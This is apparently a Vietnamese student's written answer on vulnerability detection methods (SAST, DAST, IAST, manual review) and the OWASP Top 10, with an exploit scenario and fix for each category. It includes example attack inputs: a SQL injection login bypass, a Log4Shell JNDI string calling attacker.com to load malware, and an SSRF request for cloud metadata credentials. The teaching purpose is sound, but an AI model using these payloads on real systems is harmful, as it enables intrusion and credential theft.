# TỐT NGHIỆP 2 - BUỔI 02: KỸ THUẬT PHÁT HIỆN LỖ HỔNG & OWASP TOP 10 (2025/2021)

> **Nguồn bài tập**: `Tong_hop_bai_tap_tung_buoi_TN2.docx` (Buổi 2)
> **Slide & Tài liệu tham chiếu**: `Bai 1. Tong quan ve an toan ung dung. end.pdf`

---

## Câu 1: Anh/Chị hãy trình bày các kỹ thuật phát hiện lỗ hổng an toàn ứng dụng

Trong vòng đời phát triển ứng dụng an toàn (DevSecOps / Secure SDLC), có **4 nhóm kỹ thuật phát hiện lỗ hổng chính**:

```mermaid
flowchart TD
    subgraph KTH_PhatHien["CÁC KỸ THUẬT PHÁT HIỆN LỖ HỔNG PHẦN MỀM"]
        SAST["1. Phân tích tĩnh (Static Analysis / SAST)<br>White-box: Kiểm tra mã nguồn, binary"]
        DAST["2. Phân tích động (Dynamic Analysis / DAST)<br>Black-box: Kiểm thử ứng dụng khi đang chạy"]
        IAST["3. Phân tích tương tác (Interactive / IAST)<br>Gray-box: Cài đặt Agent bên trong Runtime"]
        Manual["4. Rà soát thủ công & Đánh giá chuyên sâu<br>Code Review & Penetration Testing"]
    end
```

### 1. Phân tích tĩnh (Static Application Security Testing - SAST)
- **Bản chất**: Phân tích mã nguồn (Source code), mã byte (Bytecode) hoặc tệp thực thi (Binary) ở trạng thái nghỉ (at rest), không cần biên dịch hay khởi chạy ứng dụng (White-box testing).
- **Cơ chế**:
  - Quét tìm các hàm nguy hiểm (Banned functions: `strcpy`, `gets`, `eval`, `system`).
  - Xây dựng đồ thị luồng điều khiển (Control Flow Graph - CFG) và đồ thị luồng dữ liệu (Data Flow Graph - DFG).
  - Phân tích luồng nhiễm bẩn (Taint Analysis): Theo dõi nguồn dữ liệu đầu vào người dùng (Source) xem có đi thẳng vào các hàm thực thi nhạy cảm (Sink: câu lệnh SQL, hàm in HTML, lệnh shell) mà không qua bộ lọc (Sanitizer) hay không.
- **Ưu điểm**: Độ phủ mã nguồn 100%; phát hiện lỗ hổng ngay từ giai đoạn lập trình (Shift Left); chỉ rõ chính xác số dòng code bị lỗi.
- **Nhược điểm**: Tỷ lệ cảnh báo sai (False Positive) cao do không hiểu được ngữ cảnh chạy thực tế; không phát hiện được lỗi cấu hình môi trường hay xác thực thời gian thực.

### 2. Phân tích động (Dynamic Application Security Testing - DAST)
- **Bản chất**: Kiểm thử hộp đen (Black-box testing) trên ứng dụng đang hoạt động thực tế trên môi trường Test/Staging/Production mà không cần tiếp cận mã nguồn.
- **Cơ chế**: DAST Scanner (như OWASP ZAP, Burp Suite, Acunetix) đóng vai trò kẻ tấn công, tự động crawl toàn bộ các trang, gửi các chuỗi payload độc hại (SQLi, XSS, Path Traversal) vào các tham số HTTP (URL, Form fields, Headers) và phân tích HTTP Response (mã lỗi, thời gian phản hồi, nội dung trả về) để xác định lỗ hổng.
- **Ưu điểm**: Tỷ lệ cảnh báo sai thấp (vì lỗ hổng đã được khai thác thành công qua HTTP); kiểm thử được cả cấu hình máy chủ web, mạng và xác thực thực tế; không phụ thuộc ngôn ngữ lập trình.
- **Nhược điểm**: Không kiểm tra được toàn bộ ngóc ngách mã nguồn (độ phủ thấp); chỉ tìm thấy lỗi ở bề mặt tiếp xúc; không chỉ ra được dòng code gây lỗi.

### 3. Phân tích tương tác (Interactive Application Security Testing - IAST)
- **Bản chất**: Kỹ thuật hộp xám (Gray-box testing), kết hợp ưu điểm của cả SAST và DAST.
- **Cơ chế**: Cài đặt một bộ cảm biến (Agent) trực tiếp vào môi trường thực thi (JVM, .NET CLR, Node.js runtime). Khi ứng dụng nhận request từ DAST hoặc từ kiểm thử viên, Agent theo dõi trực tiếp luồng thực thi trong bộ nhớ, xem xét giá trị biến và câu lệnh SQL sinh ra bên trong mã nguồn.
- **Ưu điểm**: Độ chính xác cực cao, gần như triệt tiêu cảnh báo sai; chỉ ra chính xác dòng code và vị trí lỗi; hỗ trợ kiểm thử tự động trong pipeline CI/CD.

### 4. Rà soát mã nguồn thủ công (Manual Code Review) & Kiểm thử xâm nhập (Penetration Testing)
- **Bản chất**: Do chuyên gia an toàn thông tin giàu kinh nghiệm trực tiếp thực hiện.
- **Vai trò**: Bắt buộc phải có để phát hiện các **lỗ hổng logic nghiệp vụ (Business Logic Flaws)**, lỗ hổng phân quyền phức tạp (IDOR, Broken Access Control) mà các công cụ tự động (SAST/DAST/IAST) hoàn toàn không thể nhận biết được.

---

## Câu 2: Bản chất lỗ hổng, 05 biện pháp ngăn ngừa chung, ví dụ, kịch bản khai thác và biện pháp ngăn ngừa tương ứng với 10 lỗ hổng OWASP TOP 10

### 1. Bản chất của lỗ hổng an toàn ứng dụng
- **Định nghĩa**: Lỗ hổng an toàn ứng dụng (Security Vulnerability) là một điểm yếu hoặc sai sót trong quá trình thiết kế, lập trình, cấu hình hoặc triển khai hệ thống phần mềm, tạo điều kiện cho kẻ tấn công xâm phạm vào các mục tiêu an ninh (tính bí mật, tính toàn vẹn, tính khả dụng) của hệ thống.
- **Gốc rễ nguyên nhân**:
  1. *Không kiểm soát dữ liệu đầu vào (Lack of Input Validation)*: Tin tưởng mù quáng vào dữ liệu người dùng gửi lên.
  2. *Lỗi phân quyền và xác thực (Broken Authentication & Access Control)*: Thiếu kiểm tra quyền sở hữu đối tượng ở phía server.
  3. *Sai sót trong quản lý cấu hình và phụ thuộc (Misconfiguration & Vulnerable Dependencies)*: Dùng mật khẩu mặc định, thư viện lỗi thời có sẵn CVE.
  4. *Rò rỉ dữ liệu qua xử lý lỗi (Improper Error Handling)*: In toàn bộ stack trace hoặc câu lệnh SQL lỗi ra màn hình.

### 2. 05 biện pháp ngăn ngừa chung (General Prevention Measures)
1. **Kiểm tra và chuẩn hóa dữ liệu đầu vào (Strict Input Validation & Sanitization)**:
   - Sử dụng danh sách trắng (Allow-list) kiểm tra kiểu dữ liệu, độ dài, định dạng Regex trước khi xử lý.
2. **Sử dụng truy vấn có tham số (Parameterized Queries / Prepared Statements)**:
   - Tách biệt tuyệt đối giữa lệnh thực thi và dữ liệu đầu vào để triệt tiêu hoàn toàn các lỗ hổng Injection (SQLi, Command Injection, LDAP Injection).
3. **Mã hóa dữ liệu đầu ra theo ngữ cảnh (Context-aware Output Encoding)**:
   - Mã hóa các ký tự đặc biệt (`<`, `>`, `&`, `"`, `'`) thành mã HTML Entities khi hiển thị dữ liệu người dùng ra trình duyệt để ngăn chặn XSS.
4. **Kiểm soát truy cập và xác thực mạnh mẽ (Enforce Robust Authentication & Access Control)**:
   - Mặc định từ chối (Default Deny), kiểm tra quyền sở hữu đối tượng ở cấp độ từng dòng code/endpoint trên Server, áp dụng xác thực đa nhân tố (MFA).
5. **Cập nhật bảo mật và phòng vệ đa tầng (Patch Management & Defense-in-Depth)**:
   - Rà soát phụ thuộc (SCA - Software Composition Analysis), vô hiệu hóa các tính năng thừa, tắt debug mode trên production, triển khai WAF (Web Application Firewall).

---

### 3. Phân tích chi tiết 10 lỗ hổng OWASP Top 10

#### A01: Broken Access Control (Lỗi kiểm soát truy cập) - Đứng đầu OWASP Top 10
- **Bản chất**: Ứng dụng không kiểm tra hoặc kiểm tra lỏng lẻo quyền hạn của người dùng đối với các tài nguyên hoặc chức năng nhạy cảm trên máy chủ.
- **Ví dụ lỗ hổng (IDOR - Insecure Direct Object References)**:
  `GET /view_receipt.php?invoice_id=1234`
- **Kịch bản khai thác**:
  User A (ID 100) đăng nhập hợp pháp, xem hóa đơn của mình tại `invoice_id=1234`. User A sửa tham số trên URL thành `invoice_id=1235` (hóa đơn của User B). Do server không kiểm tra `user_id` trong hóa đơn có khớp với phiên đăng nhập hay không, server trả về toàn bộ thông tin thanh toán cá nhân của User B.
- **Biện pháp ngăn ngừa**:
  Luôn kiểm tra quyền sở hữu ở phía server: `SELECT * FROM invoices WHERE id = ? AND user_id = ?`. Áp dụng kiểm soát truy cập dựa trên vai trò (RBAC) chặt chẽ.

---

#### A02: Cryptographic Failures (Lỗi mật mã)
- **Bản chất**: Sử dụng thuật toán mật mã lỗi thời, yếu (MD5, SHA-1, DES), sinh số ngẫu nhiên không an toàn, hoặc lưu truyền dữ liệu nhạy cảm dưới dạng bản rõ (plaintext).
- **Ví dụ**: Lưu mật khẩu người dùng trong DB bằng `md5($password)`.
- **Kịch bản khai thác**: Kẻ tấn công trộm được cơ sở dữ liệu (qua SQLi), tra cứu bảng băm cầu vồng (Rainbow Table) hoặc brute-force để giải mã toàn bộ mật khẩu người dùng trong vài giây.
- **Biện pháp ngăn ngừa**:
  Băm mật khẩu bằng thuật toán thích ứng hiện đại có Salt mạnh: `bcrypt`, `Argon2id`, hoặc `PBKDF2`. Bắt buộc dùng HTTPS/TLS 1.3 cho toàn bộ dữ liệu truyền tải.

---

#### A03: Injection (Các lỗ hổng tiêm mã - SQLi, Command Injection, XSS)
- **Bản chất**: Dữ liệu đầu vào do người dùng cung cấp bị nối trực tiếp vào câu lệnh thông dịch (SQL, OS Shell, LDAP) mà không qua kiểm duyệt, khiến máy chủ hiểu nhầm dữ liệu là lệnh thực thi.
- **Ví dụ SQL Injection**:
  `$sql = "SELECT * FROM users WHERE username = '" . $_POST['user'] . "' AND password = '" . $_POST['pass'] . "';";`
- **Kịch bản khai thác**:
  Kẻ tấn công nhập vào ô username: `' OR '1'='1' -- `
  Câu truy vấn trở thành: `SELECT * FROM users WHERE username = '' OR '1'='1' -- ' AND password = '...'`
  Mệnh đề `'1'='1'` luôn đúng, bỏ qua kiểm tra mật khẩu $\implies$ Đăng nhập trái phép với tư cách Administrator!
- **Biện pháp ngăn ngừa**:
  Sử dụng **Prepared Statements / Parameterized Queries** (PDO hoặc MySQLi with prepare):
  ```php
  $stmt = $pdo->prepare('SELECT * FROM users WHERE username = ? AND password = ?');
  $stmt->execute([$user, $pass]);
  ```

---

#### A04: Insecure Design (Thiết kế không an toàn)
- **Bản chất**: Thiếu sót trong kiến trúc và mô hình hóa hiểm họa ngay từ giai đoạn thiết kế nghiệp vụ (Security by Design).
- **Ví dụ**: Chức năng "Quên mật khẩu" chỉ yêu cầu người dùng trả lời câu hỏi: "Màu sắc bạn thích là gì?" hoặc không giới hạn số lần thử OTP.
- **Kịch bản khai thác**: Kẻ tấn công dùng tool tự động thử tất cả các màu sắc phổ biến hoặc vét cạn 10.000 mã OTP 4 số để reset mật khẩu của nạn nhân.
- **Biện pháp ngăn ngừa**:
  Thực hiện Threat Modeling (mô hình hóa hiểm họa STRIDE) từ pha thiết kế; áp dụng Rate Limiting, khóa tài khoản khi nhập sai quá ngưỡng, gửi link xác thực ngẫu nhiên có hạn sử dụng ngắn (15 phút).

---

#### A05: Security Misconfiguration (Cấu hình an ninh sai sót)
- **Bản chất**: Sử dụng cấu hình mặc định không an toàn, mở các cổng dịch vụ không dùng, bật tính năng gỡ lỗi (Debug mode) trên production, phân quyền thư mục quá rộng (chmod 777).
- **Ví dụ**: Bật `display_errors = On` trong `php.ini` trên production; để lộ trang quản trị phpMyAdmin với tài khoản mặc định `root` không mật khẩu.
- **Kịch bản khai thác**: Kẻ tấn công nhập dữ liệu sai để hệ thống in ra thông báo lỗi chi tiết chứa tên database, phiên bản PHP, đường dẫn thư mục gốc trên server (`/var/www/html/...`), từ đó xây dựng payload khai thác chuẩn xác.
- **Biện pháp ngăn ngừa**:
  Tắt toàn bộ hiển thị lỗi trên production (`display_errors = Off`); thay đổi toàn bộ thông tin đăng nhập mặc định; loại bỏ các tính năng, thư viện demo không sử dụng; thiết lập các HTTP Security Headers (`Content-Security-Policy`, `X-Frame-Options`, `X-Content-Type-Options`).

---

#### A06: Vulnerable and Outdated Components (Thành phần có lỗ hổng và lỗi thời)
- **Bản chất**: Sử dụng các thư viện bên thứ ba (Third-party libraries), framework (Laravel, Spring), plugin hoặc module mã nguồn mở đã cũ và có sẵn lỗ hổng bảo mật công khai (CVE).
- **Ví dụ**: Hệ thống sử dụng thư viện Log4j phiên bản cũ bị dính lỗ hổng Log4Shell (CVE-2021-44228).
- **Kịch bản khai thác**: Kẻ tấn công gửi chuỗi JNDI `${jndi:ldap://attacker.com/malware}` vào ô tìm kiếm hoặc User-Agent header; thư viện Log4j tự động kết nối và tải mã độc về thực thi $\implies$ Chiếm toàn quyền máy chủ (RCE).
- **Biện pháp ngăn ngừa**:
  Kiểm tra và cập nhật định kỳ bằng công cụ phân tích phụ thuộc (SCA: `npm audit`, `snyk`, `owasp dependency-check`); loại bỏ các thư viện không còn được duy trì.

---

#### A07: Identification and Authentication Failures (Lỗi định danh và xác thực)
- **Bản chất**: Hệ thống xác thực yếu, cho phép tấn công vét cạn (Brute-force / Credential Stuffing), quản lý phiên làm việc kém (Session Hijacking / Session Fixation), không hủy phiên khi đăng xuất.
- **Ví dụ**: Phiên đăng nhập không hết hạn (No session timeout); không sinh lại session ID mới sau khi đăng nhập thành công (`session_regenerate_id()`).
- **Kịch bản khai thác**: Kẻ tấn công lừa nạn nhân bấm vào link có đính sẵn session ID cố định; sau khi nạn nhân đăng nhập thành công, kẻ tấn công dùng lại session ID đó để mạo danh nạn nhân.
- **Biện pháp ngăn ngừa**:
  Bắt buộc xác thực đa nhân tố (MFA); áp dụng chính sách mật khẩu mạnh; giới hạn số lần đăng nhập sai (Account lockout / Rate limiting); sinh mới Session ID ngay sau khi đăng nhập và hủy phiên hoàn toàn khi logout.

---

#### A08: Software and Data Integrity Failures (Lỗi toàn vẹn phần mềm và dữ liệu)
- **Bản chất**: Ứng dụng tin tưởng vào các đoạn mã hoặc dữ liệu mà không kiểm tra chữ ký số hoặc tính toàn vẹn; đặc biệt là lỗ hổng giải tuần tự hóa dữ liệu không an toàn (Insecure Deserialization).
- **Ví dụ**: Dùng hàm `unserialize($_COOKIE['data'])` trong PHP đối với dữ liệu người dùng gửi lên.
- **Kịch bản khai thác**: Kẻ tấn công tạo payload PHP Object Injection, gửi vào cookie; hàm `unserialize` kích hoạt các hàm ma thuật (`__wakeup()`, `__destruct()`) của các class trong ứng dụng, dẫn đến thực thi mã tùy ý (RCE).
- **Biện pháp ngăn ngừa**:
  Tuyệt đối không giải tuần tự hóa dữ liệu nhạy cảm từ người dùng; sử dụng định dạng dữ liệu an toàn như JSON (`json_decode`); kiểm tra chữ ký số HMAC trên các bản cập nhật phần mềm.

---

#### A09: Security Logging and Monitoring Failures (Lỗi ghi nhật ký và giám sát)
- **Bản chất**: Hệ thống không ghi log các sự kiện an ninh quan trọng (đăng nhập thất bại, truy cập trái phép, lỗi hệ thống) hoặc không có cơ chế giám sát, cảnh báo thời gian thực khi có hành vi bất thường.
- **Kịch bản khai thác**: Kẻ tấn công chạy tool brute-force hàng triệu mật khẩu trong nhiều tuần liền hoặc trộm cắp dữ liệu nhưng hệ thống không ghi lại IP, không gửi cảnh báo cho quản trị viên; cuộc tấn công kéo dài nhiều tháng mà không bị phát hiện.
- **Biện pháp ngăn ngừa**:
  Ghi log đầy đủ mọi sự kiện xác thực, phân quyền và lỗi an ninh; đảm bảo log không chứa thông tin nhạy cảm (mật khẩu, số thẻ); tập trung log về hệ thống SIEM và thiết lập cảnh báo tự động khi có bất thường.

---

#### A10: Server-Side Request Forgery (SSRF - Giả mạo yêu cầu phía máy chủ)
- **Bản chất**: Ứng dụng web nhận một URL từ phía người dùng và thực hiện gọi request tới URL đó từ phía máy chủ mà không xác thực địa chỉ IP đích.
- **Ví dụ**: Chức năng xem trước ảnh: `GET /fetch_image.php?url=http://example.com/pic.jpg`
- **Kịch bản khai thác**:
  Kẻ tấn công truyền vào URL nội bộ hoặc metadata của máy chủ đám mây:
  `GET /fetch_image.php?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/`
  Máy chủ web tự động gửi request đến địa chỉ nội bộ này và trả về khóa bí mật AWS Access Key cho hacker!
- **Biện pháp ngăn ngừa**:
  Phân tách mạng; sử dụng danh sách trắng (Allow-list) các domain/protocol được phép; chặn tuyệt đối các dải IP nội bộ/loopback (`127.0.0.1`, `10.0.0.0/8`, `192.168.0.0/16`, `169.254.169.254`).
